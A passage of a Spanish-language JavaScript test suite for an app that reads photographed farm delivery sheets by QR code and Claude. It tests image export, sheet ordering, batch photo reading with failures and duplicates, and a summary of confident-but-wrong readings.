    primeraCelda.destino.x, primeraCelda.destino.y, primeraCelda.destino.w, primeraCelda.destino.h
  ], 'drawImage debe usar origen y destino tal cual los da componerLaminas, sin multiplicar por K');

  const primerTexto = dom.fillTextCalls[0];
  assert.ok(primerTexto.fillStyle === 'rgb(192, 0, 0)' || primerTexto.fillStyle === '#C00000');
  assert.strictEqual(primerTexto.font, 'bold 22px sans-serif');
  assert.strictEqual(primerTexto.t, primeraCelda.id);
  assert.strictEqual(dom.toDataUrlCalls[0].mime, 'image/jpeg');
  assert.strictEqual(dom.toDataUrlCalls[0].calidad, 0.85);

  // Hoja entera escalada a 2400px de lado mayor y JPEG 0.85
  dom.toDataUrlCalls.length = 0;
  dom.SLLeerHoja.exportarHojaJpeg(canvasHoja, 2400);
  const lastExport = dom.toDataUrlCalls[dom.toDataUrlCalls.length - 1];
  assert.strictEqual(Math.max(lastExport.width, lastExport.height), 2400);
  assert.strictEqual(lastExport.mime, 'image/jpeg');
  assert.strictEqual(lastExport.calidad, 0.85);
});

// ============================================================================
// 12. Varias fotos (G.2): 3 fotos con la 2ª ilegible, 6 mezcladas en orden exacto
//     con sin-fecha al final y tipo por QR (nunca nombre), y foto repetida leída 1 vez
// ============================================================================
runTest('12. Varias fotos: fallo aislado no para las demás, orden exacto G.2 por QR y foto duplicada leída 1 vez', async () => {
  // 12a) Orden exacto en núcleo (y pantalla) con 6 mezcladas de 2 días + 3 tipos + 1 sin fecha
  const mezcladas = [
    { codigo: 'CARGA-H-v8', nombre_archivo: 'ENTRADA_falsa.jpg', fecha: '2026-12-20', numero_hoja: '1', id: 'c20' },
    { codigo: 'HTORO-v9', nombre_archivo: 'CARGA_falsa.jpg', fecha: '', numero_hoja: '1', id: 'sinfecha' },
    { codigo: 'CAMBIOS-v4', nombre_archivo: '01_primera.jpg', fecha: '2026-12-19', numero_hoja: '1', id: 'cam19' },
    { codigo: 'HTORO-v9', nombre_archivo: '99_ultima.jpg', fecha: '2026-12-19', numero_hoja: '2', id: 'ent19_2' },
    { codigo: 'CARGA-H-v8', nombre_archivo: '00_antes.jpg', fecha: '2026-12-19', numero_hoja: '1', id: 'c19' },
    { codigo: 'HTORO-v9', nombre_archivo: 'medio.jpg', fecha: '2026-12-20', numero_hoja: '1', id: 'ent20' },
    { codigo: 'HTORO-v9', nombre_archivo: 'otro.jpg', fecha: '2026-12-19', numero_hoja: '1', id: 'ent19_1' }
  ];
  const ordenadas = nucleo.ordenarHojasParaRevisar_(mezcladas);
  assert.deepStrictEqual(
    ordenadas.map(x => x.id),
    ['ent19_1', 'ent19_2', 'cam19', 'c19', 'ent20', 'c20', 'sinfecha'],
    'Debe ordenar: fecha asc -> ENTRADA < CAMBIOS < CARGA (por QR) -> nº hoja; sin fecha al final'
  );

  // 12b) Flujo completo en pantalla leer-hoja.html: 3 fotos con la 2ª ilegible + foto duplicada
  const llamadasApiLeer = [];
  const mapaFotos = {
    'foto1.jpg': { codigo: 'CARGA-H-v8', fecha: '2026-12-20', hoja: '1' },
    'foto2_rota.jpg': { rota: true },
    'foto3.jpg': { codigo: 'HTORO-v9', fecha: '2026-12-19', hoja: '1' }
  };

  let archivoActual = '';
  const dom = crearDomLeerHoja({
    createImageBitmap: (file) => {
      archivoActual = file.name;
      if (mapaFotos[file.name] && mapaFotos[file.name].rota) {
        return Promise.reject(new Error('Foto borrosa sin QR'));
      }
      return Promise.resolve({ width: 100, height: 100, close: () => {} });
    },
    getImageData: () => ({ width: 100, height: 100, data: new Uint8ClampedArray(100 * 100 * 4), _archivo: archivoActual }),
    SLBridge: {
      call(fnName, payload) {
        if (fnName === 'apiLeerHoja') {
          llamadasApiLeer.push(payload.codigo);
          const info = Object.values(mapaFotos).find(x => x.codigo === payload.codigo);
          return Promise.resolve({
            ok: true,
            id_lectura: 'LEC-' + llamadasApiLeer.length,
            codigo: payload.codigo,
            campos: {},
            filas_tachadas: [],
            cabecera: { fecha: info.fecha, agricultor: '42', numero_hoja: info.hoja, sigue: 'NO' },
            avisos: [],
            agricultores: {},
            sin_ia: false
          });
        }
        return Promise.resolve([]);
      }
    }
  });

  // Inyectar lector ligero en el sandbox de pantalla
  dom.sandbox.window.jsQR = () => null;
  dom.sandbox.window.PLANTILLAS_HOJAS = { 'HTORO-v9': { cols: ['PROD', 'CAJAS'], filas: [] }, 'CARGA-H-v8': { cols: ['PROD', 'CAJAS'], filas: [] } };
  dom.sandbox.window.LectorHojas = {
    VERSION: 3,
    K: 3,
    leer(imData) {
      const info = mapaFotos[imData._archivo];
      if (!info || info.rota) return { ok: false, error: 'No se ve el QR' };
      return { ok: true, codigo: info.codigo, filas: [], recortes: [], avisos: [], hoja: { width: 100, height: 100, data: new Uint8ClampedArray(16) } };
    },
    componerLaminas: () => [{ ancho: 1500, alto: 400, celdas: [] }]
  };

  // Enviar 4 entradas donde foto1.jpg viene repetida dos veces y foto2_rota.jpg falla
  const f1 = { name: 'foto1.jpg', type: 'image/jpeg', size: 12345, lastModified: 1000 };
  const f1Dup = { name: 'foto1.jpg', type: 'image/jpeg', size: 12345, lastModified: 1000 };
  const f2Rota = { name: 'foto2_rota.jpg', type: 'image/jpeg', size: 555, lastModified: 1001 };
  const f3 = { name: 'foto3.jpg', type: 'image/jpeg', size: 67890, lastModified: 1002 };

  const resLote = await dom.SLLeerHoja.leerArchivos([f1, f2Rota, f3, f1Dup]);
  assert.strictEqual(resLote.ok, true);
  assert.strictEqual(llamadasApiLeer.length, 2, 'La foto duplicada solo se lee una vez y la rota no llama a apiLeerHoja');
  assert.strictEqual(resLote.errores.length, 1, 'La foto rota queda registrada en errores');
  assert.strictEqual(resLote.leidas.length, 2, 'Las otras 2 se leen correctamente');
  // Orden de revisión: HTORO-v9 del 19/12 antes que CARGA-H-v8 del 20/12
  assert.strictEqual(resLote.leidas[0].codigo, 'HTORO-v9');
  assert.strictEqual(resLote.leidas[1].codigo, 'CARGA-H-v8');
  assert.strictEqual(dom.SLLeerHoja.hojasPendientesSinGuardar(), 2);

  // Intentar volver con hojas sin guardar muestra aviso «Quedan 2 hojas sin guardar.»
  dom.document.getElementById('btnLeerHojaVolver').click();
  assert.strictEqual(dom.document.getElementById('lhAvisoSinGuardar').classList.contains('sl-hidden'), false);
  assert.strictEqual(dom.document.getElementById('lhAvisoSinGuardarTxt').textContent, 'Quedan 2 hojas sin guardar.');
});

// ============================================================================
// 13. apiResumenLecturas: cuenta bien un error sin aviso fabricado y desglose por modelo
// ============================================================================
runTest('13. apiResumenLecturas cuenta bien errores sin aviso (seguro != confirmado), % bien y desglose por modelo', () => {
  const camposOk = camposOkEntrada();
  const { env, svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(camposOk, { input_tokens: 1000, output_tokens: 200 }), crearRespAnthropic(camposOk, { input_tokens: 1000, output_tokens: 200 })] },
    agricultores: [{ numero: '42', nombre: 'Ag 42', activo: true }]
  });

  // Hoja 1 con Sonnet: f1c1 fue propuesto seguro '45', pero el humano confirma '48' -> 1 ERROR SIN AVISO!
  const lec1 = conContextoDePrueba_('Encargado13', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
  assert.strictEqual(lec1.campos.f1c1.d, false);
  assert.strictEqual(lec1.campos.f1c1.p, '45');

  const conf1 = conContextoDePrueba_('Encargado13', 'ENCARGADO', () => svc.confirmarHoja(lec1.id_lectura, {
    codigo: 'HTORO-v9',
    fecha: '2026-12-20',
    agricultor: '42',
    numero_hoja: '1',
    sigue: 'NO',
    campos: { f1c1: '48', f1c3: '540', sigue: 'NO' }, // f1c1 cambia de 45 (seguro!) a 48 -> error sin aviso
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 48, kilos: 540, pale: 'EURO' }]
  }));
  assert.strictEqual(conf1.ok, true);

  const resumen = conContextoDePrueba_('Encargado13', 'ENCARGADO', () => svc.resumenLecturas({ dias: 7 }));
  assert.strictEqual(resumen.hojas, 1);
  assert.strictEqual(resumen.campos, 3);
  assert.strictEqual(resumen.errores_sin_aviso, 1, 'Debe contar exactamente 1 error sin aviso fabricado');
  assert.strictEqual(resumen.pct_bien, 66.7);
  assert.ok(resumen.coste_medio_usd > 0);
  assert.ok(resumen.por_modelo['claude-sonnet-5-5'], 'Debe desglosar por modelo');
  assert.strictEqual(resumen.por_modelo['claude-sonnet-5-5'].hojas, 1);
  assert.strictEqual(resumen.por_modelo['claude-sonnet-5-5'].errores_sin_aviso, 1);
  assert.strictEqual(env.repo.getHojasLecturas().length, 1);
});

// ============================================================================
// Runner
// ============================================================================
(async function main() {
  console.log('================================================================');
  console.log(' TEST SUITE T-089 — CLAUDE LEE LA HOJA');
  console.log('================================================================\n');

  for (const item of queue) {
    try {
      await item.fn();
      passed++;
      console.log(`  ✅ [PASS] ${item.nombre}`);
    } catch (err) {
      failed++;
      console.error(`  ❌ [FAIL] ${item.nombre}`);
      console.error(`     Error: ${err && err.stack ? err.stack : err}`);
    }
  }

  console.log('\n================================================================');
  console.log(` RESULTADOS SUITE T-089: ${passed} SUPERADAS | ${failed} FALLIDAS`);
  console.log('================================================================\n');

  if (failed > 0) process.exit(1);
})();
